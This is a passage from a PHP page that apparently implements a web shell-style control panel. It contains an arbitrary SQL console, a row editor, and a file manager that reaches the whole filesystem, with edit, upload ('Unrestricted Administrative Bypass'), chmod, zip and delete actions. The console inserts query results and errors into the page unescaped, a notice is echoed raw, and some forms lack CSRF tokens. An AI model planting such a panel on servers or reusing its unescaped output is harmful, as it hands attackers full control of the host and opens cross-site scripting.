            <table class="table">
              <thead><tr>
                <?php foreach(array_keys($db_data[0]) as $col): ?><th><?=htmlspecialchars($col)?></th><?php endforeach; ?>
                <th>Actions</th>
              </tr></thead>
              <tbody>
              <?php foreach($db_data as $row): ?>
                <tr class="editable-row" onclick="editRow('<?=htmlspecialchars($current_database)?>', '<?=htmlspecialchars($current_table)?>', '<?=htmlspecialchars($primary_key)?>', '<?=htmlspecialchars($row[$primary_key] ?? '')?>', <?=htmlspecialchars(json_encode($row, JSON_HEX_QUOT|JSON_HEX_APOS|JSON_HEX_AMP|JSON_HEX_TAG))?>)">
                  <?php foreach($row as $val): ?><td><?=htmlspecialchars($val ?? 'NULL')?></td><?php endforeach; ?>
                  <td onclick="event.stopPropagation()">
                    <form method="post" class="inline-form">
                      <input type="hidden" name="database" value="<?=htmlspecialchars($current_database)?>"><input type="hidden" name="table" value="<?=htmlspecialchars($current_table)?>">
                      <input type="hidden" name="primary_key" value="<?=htmlspecialchars($primary_key)?>"><input type="hidden" name="primary_value" value="<?=htmlspecialchars($row[$primary_key] ?? '')?>">
                      <button type="submit" name="delete_row" class="btn btn-danger btn-sm" onclick="return confirm('Delete this row?')">Delete</button>
                    </form>
                  </td>
                </tr>
              <?php endforeach; ?>
              </tbody>
            </table>
          </div>
        <?php else: ?><p>Empty dataset matrix trace logs matching rows.</p><?php endif; ?>
      <?php endif; ?>

      <h3>Asynchronous SQL Console Terminal</h3>
      <form id="ajaxConsoleQueryForm" onsubmit="runAjaxConsoleSql(event)">
        <textarea id="ajaxConsoleSqlText" placeholder="SELECT * FROM table LIMIT 10;"></textarea>
        <div style="margin-top:10px">
          <button type="submit" class="btn btn-primary">Run Asynchronous Query</button>
        </div>
      </form>
      <div id="ajaxConsoleOutputLog" class="hidden" style="margin-top:15px;"><h4>API Return Grid Context</h4><div id="ajaxReturnLogContainer"></div></div>

      <div id="editModal" class="modal">
        <div class="modal-content">
          <div class="modal-header"><h3>Edit Record Mutation Panel</h3><button class="modal-close" onclick="closeModal()">&times;</button></div>
          <form method="post" id="editForm">
            <input type="hidden" name="database" id="editDatabase"><input type="hidden" name="table" id="editTable">
            <input type="hidden" name="primary_key" id="editPrimaryKey"><input type="hidden" name="primary_value" id="editPrimaryValue">
            <div id="editFields" style="max-height:350px; overflow-y:auto; padding-right:4px;"></div>
            <div style="margin-top:16px; text-align:right;">
              <button type="button" class="btn btn-warning" onclick="closeModal()" style="margin-right:6px;">Cancel</button>
              <button type="submit" name="update_row" class="btn btn-success">Update</button>
            </div>
          </form>
        </div>
      </div>

      <script>
      function editRow(database, table, primaryKey, primaryValue, rowData) {
          document.getElementById('editDatabase').value = database; document.getElementById('editTable').value = table;
          document.getElementById('editPrimaryKey').value = primaryKey; document.getElementById('editPrimaryValue').value = primaryValue;
          const fieldsContainer = document.getElementById('editFields'); fieldsContainer.innerHTML = '';
          
          for (const [key, value] of Object.entries(rowData)) {
              const formGroup = document.createElement('div'); formGroup.className = 'form-group';
              const label = document.createElement('label'); label.className = 'form-label'; label.textContent = key;
              if (key === primaryKey) label.textContent += ' (Primary Key Context)';
              const input = document.createElement('input'); input.type = 'text'; input.name = 'data[' + key + ']'; input.value = value ?? '';
              if (key === primaryKey) { input.readOnly = true; input.style.background = '#0d0e12'; input.style.color = '#64748b'; }
              formGroup.appendChild(label); formGroup.appendChild(input); fieldsContainer.appendChild(formGroup);
          }
          document.getElementById('editModal').style.display = 'block';
      }
      function closeModal() { document.getElementById('editModal').style.display = 'none'; }
      window.onclick = function(e) { if (e.target === document.getElementById('editModal')) closeModal(); }
      
      function runAjaxConsoleSql(e) {
          e.preventDefault();
          let sql = document.getElementById('ajaxConsoleSqlText').value; if(!sql.trim()) return;
          let container = document.getElementById('ajaxReturnLogContainer'); container.innerHTML = "Processing system transaction parameters matching loops...";
          document.getElementById('ajaxConsoleOutputLog').classList.remove('hidden');
          
          let xhr = new XMLHttpRequest(); xhr.open('POST', '?api=db_query', true); xhr.setRequestHeader('X-Requested-With', 'XMLHttpRequest');
          xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
          xhr.onload = function() {
              let res = JSON.parse(this.responseText);
              if(!res.success) { container.innerHTML = `<div style="color:var(--danger)">❌ Engine Failure: ${res.error}</div>`; return; }
              if(res.type === 'modify') { container.innerHTML = `<div style="color:var(--success)">✅ Transaction successful. Rows affected: ${res.affected}</div>`; }
              else if(res.type === 'select') {
                  if(res.data.length === 0) { container.innerHTML = '<div class="small">Empty dataset trace returned.</div>'; return; }
                  let html = '<div style="overflow-x:auto;"><table class="table"><thead><tr>';
                  Object.keys(res.data[0]).forEach(k => html += `<th>${k}</th>`);
                  html += '</tr></thead><tbody>';
                  res.data.forEach(row => {
                      html += '<tr>'; Object.values(row).forEach(v => html += `<td>${v !== null ? v : 'NULL'}</td>`); html += '</tr>';
                  });
                  html += '</tbody></table></div>'; container.innerHTML = html;
              }
          }; xhr.send("query=" + encodeURIComponent(sql));
      }
      </script>
    <?php endif; ?>
  </div>

<?php elseif($tab==='files'): ?>
  <div class="card">
    <h2>File Architecture Tree Manager</h2>
    <?php if($notice) echo '<div class="notice">'.$notice.'</div>'; ?>
    
    <?php if(is_file($current) && (isset($_GET['view']) || isset($_GET['edit']))): ?>
      <div class="breadcrumb">
        <?php foreach(build_breadcrumbs(dirname($current)) as $bc): ?>
          <a href="<?=htmlspecialchars($bc['href'])?>"><?=htmlspecialchars($bc['label'])?></a> <span class="small">/</span>
        <?php endforeach; ?>
        <span style="padding:6px 10px;background:#0d0e12;border-radius:6px;border:1px solid #262933; color:var(--accent)"><?=htmlspecialchars(basename($current))?></span>
      </div>

      <div class="file-actions">
        <h3>Target Component Node: <?=htmlspecialchars(basename($current))?></h3>
        <div class="action-buttons">
          <a href="?tab=files&p=<?=urlencode(dirname($current))?>" class="btn">Back to Directory Container</a>
          <a href="?tab=files&p=<?=urlencode($current)?>&view=1" class="btn <?= $viewFile?'active':'' ?>">View Text</a>
          <?php if(isTextLike($current) && @filesize($current) <= MAX_EDIT_BYTES): ?>
            <a href="?tab=files&p=<?=urlencode($current)?>&edit=1" class="btn <?= $editFile?'active':'' ?>">Edit Code Source</a>
          <?php endif; ?>
          <a href="?tab=files&p=<?=urlencode($current)?>&dl=1" class="btn btn-success">Download Binary Stream</a>
          
          <form method="post" class="inline-form">
            <input type="hidden" name="action_csrf" value="<?=htmlspecialchars(csrf_token())?>"><input type="hidden" name="target" value="<?=htmlspecialchars($current)?>"><input type="hidden" name="action" value="delete">
            <button type="submit" class="btn btn-danger" onclick="return confirm('Purge object tracking reference?')">Delete</button>
          </form>
        </div>
        
        <div class="file-info" style="margin-top:16px;padding:12px;background:#0d0e12;border-radius:6px; border:1px solid #262933">
          <strong>Resource Attributes Metadata:</strong><br>
          Size Check: <?=humanSize(@filesize($current))?><br>Mode Mask: <?=permString($current)?><br>System Owner: <?=ownerGroup($current)?><br>Last Transformation: <?=@filemtime($current)?date('Y-m-d H:i:s', @filemtime($current)):'—'?>
        </div>
      </div>

      <?php if($editFile): ?>
        <form method="post" id="ace_editor_form" onsubmit="syncAceValueBeforePost(event)">
          <input type="hidden" name="save_csrf" value="<?=htmlspecialchars(csrf_token())?>">
          <h4>Editing Code Frame: <?=htmlspecialchars(basename($current))?></h4>
          <input type="hidden" name="savefile" id="raw_editor_payload_textarea">
          <div id="ace_editor_instance"></div>
          <div style="margin-top:10px">
            <button type="submit" class="btn btn-success">Commit Changes to Storage</button>
            <a href="?tab=files&p=<?=urlencode($current)?>&view=1" class="btn">Cancel</a>
          </div>
        </form>
        <script>
        var editor = ace.edit("ace_editor_instance"); editor.setTheme("ace/theme/twilight");
        <?php 
          $extMode = strtolower(pathinfo($current, PATHINFO_EXTENSION));
          if($extMode === 'js') $extMode = 'javascript'; if($extMode === 'py') $extMode = 'python';
          if(in_array($extMode, ['html','css','php','javascript','python','sql','json','xml','yaml'])) {
              echo 'editor.session.setMode("ace/mode/' . $extMode . '");';
          } else { echo 'editor.session.setMode("ace/mode/text");'; }
        ?>
        editor.setValue(<?= json_encode($fileContent, JSON_HEX_TAG|JSON_HEX_AMP|JSON_INVALID_UTF8_SUBSTITUTE) ?: '""' ?>, -1); editor.session.setUseWrapMode(true);
        function syncAceValueBeforePost(e) { document.getElementById('raw_editor_payload_textarea').value = editor.getValue(); }
        </script>
      <?php elseif($viewFile): ?>
        <h4>Viewing: <?=htmlspecialchars(basename($current))?></h4><pre class="pre"><?=htmlspecialchars($fileContent)?></pre>
      <?php endif; ?>

    <?php else: ?>
      <?php $dir_to_display = is_dir($current) ? $current : dirname($current); ?>
      <div class="breadcrumb"><?php foreach(build_breadcrumbs($dir_to_display) as $bc){echo '<a href="'.htmlspecialchars($bc['href']).'">'.htmlspecialchars($bc['label']).'</a>'; echo '<span class="small" style="color:var(--text-muted); margin:0 4px;">/</span>';} ?></div>

      <form method="get" style="margin-bottom:16px">
        <input type="hidden" name="tab" value="files">
        <input type="text" name="p" value="<?=htmlspecialchars($dir_to_display)?>" style="width:300px;display:inline-block">
        <button type="submit" class="btn">Go</button>
      </form>

      <table class="table">
        <thead><tr><th>Resource Identity Label</th><th>Capacity Check</th><th>Last Transformation</th><th>Mode Mask</th><th>System Owner</th><th>Operational Actions Matrix</th></tr></thead>
        <tbody>
          <?php if($dir_to_display !== '/'): ?>
            <tr><td>📁 <a href="?tab=files&p=<?=urlencode(dirname($dir_to_display))?>" style="color:var(--accent); text-decoration:none;">.. (Upper Level Container)</a></td><td>—</td><td>—</td><td>—</td><td>—</td><td>—</td></tr>
          <?php endif; ?>
          
          <?php foreach($items as $it): ?>
            <tr>
              <td><?= $it['isDir'] ? '📁' : '📄' ?> <a href="?tab=files&p=<?=urlencode($it['rel'])?><?= !$it['isDir'] ? '&view=1' : '' ?>" style="color:<?= $it['isDir']?'var(--accent)':'var(--text)' ?>; text-decoration:none;"><?=htmlspecialchars($it['name'])?></a></td>
              <td><?= $it['isDir'] ? '—' : humanSize((int)$it['size']) ?></td>
              <td><?= $it['mtime'] ? date('Y-m-d H:i:s', $it['mtime']) : '—' ?></td>
              <td><?=htmlspecialchars($it['perm'])?></td>
              <td><?=htmlspecialchars($it['own'])?></td>
              <td>
                <div style="display:inline-flex; gap:4px; align-items:center;">
                  <?php if(!$it['isDir']): ?>
                    <a href="?tab=files&p=<?=urlencode($it['rel'])?>&view=1" class="btn btn-sm" style="padding:3px 8px; font-size:11px;">View</a>
                    <?php if(isTextLike($it['rel']) && @filesize($it['rel']) <= MAX_EDIT_BYTES): ?>
                      <a href="?tab=files&p=<?=urlencode($it['rel'])?>&edit=1" class="btn btn-sm btn-primary" style="padding:3px 8px; font-size:11px;">Edit</a>
                    <?php endif; ?>
                    <a href="?tab=files&p=<?=urlencode($it['rel'])?>&dl=1" class="btn btn-success btn-sm" style="padding:3px 8px; font-size:11px;">DL</a>
                    <?php if(strtolower(pathinfo($it['name'], PATHINFO_EXTENSION)) === 'zip'): ?>
                      <form method="post" class="inline-form">
                        <input type="hidden" name="action_csrf" value="<?=csrf_token()?>"><input type="hidden" name="target" value="<?=htmlspecialchars($it['rel'])?>"><input type="hidden" name="action" value="unzip">
                        <button class="btn btn-warning btn-sm" style="padding:3px 8px; font-size:11px;">Unzip</button>
                      </form>
                    <?php endif; ?>
                  <?php endif; ?>

                  <form method="post" class="inline-form">
                    <input type="hidden" name="action_csrf" value="<?=csrf_token()?>"><input type="hidden" name="target" value="<?=htmlspecialchars($it['rel'])?>"><input type="hidden" name="action" value="zip">
                    <button class="btn btn-sm" style="background:#475569; padding:3px 8px; font-size:11px;">Zip</button>
                  </form>
                  <form method="post" class="inline-form">
                    <input type="hidden" name="action_csrf" value="<?=csrf_token()?>"><input type="hidden" name="target" value="<?=htmlspecialchars($it['rel'])?>"><input type="hidden" name="action" value="delete">
                    <button type="submit" class="btn btn-danger btn-sm" style="padding:3px 8px; font-size:11px;" onclick="return confirm('Purge object tracking reference?')">Del</button>
                  </form>
                  <form method="post" class="inline-form">
                    <input type="hidden" name="action_csrf" value="<?=csrf_token()?>"><input type="hidden" name="target" value="<?=htmlspecialchars($it['rel'])?>"><input type="hidden" name="action" value="rename">
                    <input name="newname" placeholder="Rename" value="<?=htmlspecialchars($it['name'])?>" style="width:100px;padding:3px;font-size:11px;background:#0d0e12;border:1px solid #262933;color:#fff;">
                    <button class="btn btn-sm" style="padding:3px 8px; font-size:11px;">Ren</button>
                  </form>
                  <form method="post" class="inline-form">
                    <input type="hidden" name="action_csrf" value="<?=csrf_token()?>"><input type="hidden" name="target" value="<?=htmlspecialchars($it['rel'])?>"><input type="hidden" name="action" value="chmod">
                    <input name="perm" placeholder="644" style="width:45px;padding:3px;font-size:11px;background:#0d0e12;border:1px solid #262933;color:#fff;">
                    <button class="btn btn-sm" style="padding:3px 8px; font-size:11px;">Chm</button>
                  </form>
                </div>
              </td>
            </tr>
          <?php endforeach; ?>
          <?php if(empty($items)): ?><tr><td colspan="6" class="small">Empty container registry log block map mappings.</td></tr><?php endif; ?>
        </tbody>
      </table>

      <div style="display:grid; grid-template-columns:1fr 1fr; gap:20px; margin-top:20px;">
        <div class="card" style="margin:0;">
          <h4>Upload file resource target</h4>
          <form method="post" enctype="multipart/form-data">
            <input type="file" name="fileup" style="margin-bottom:10px;"><br>
            <button type="submit" class="btn">Inject Stream Payload</button>
            <div class="small" style="margin-top:8px; color:var(--text-muted);">Profile Level Scope: Unrestricted Administrative Bypass — Capacity Boundary Max: 100MB</div>
          </form>
        </div>
        <div class="card" style="margin:0;">
          <h4>Allocate Virtual Node Container Directory</h4>
          <form method="post">
            <input type="hidden" name="action_csrf" value="<?=htmlspecialchars(csrf_token())?>"><input type="hidden" name="target" value="<?=htmlspecialchars($dir_to_display)?>"><input type="hidden" name="action" value="mkdir">
            <input type="text" name="newname" placeholder="Directory Name Tag" style="margin-bottom:10px;" required><br>
            <button type="submit" class="btn">Construct Container</button>
          </form>
        </div>
      </div>
    <?php endif; ?>
  </div>
<?php endif; ?>
</div></body></html>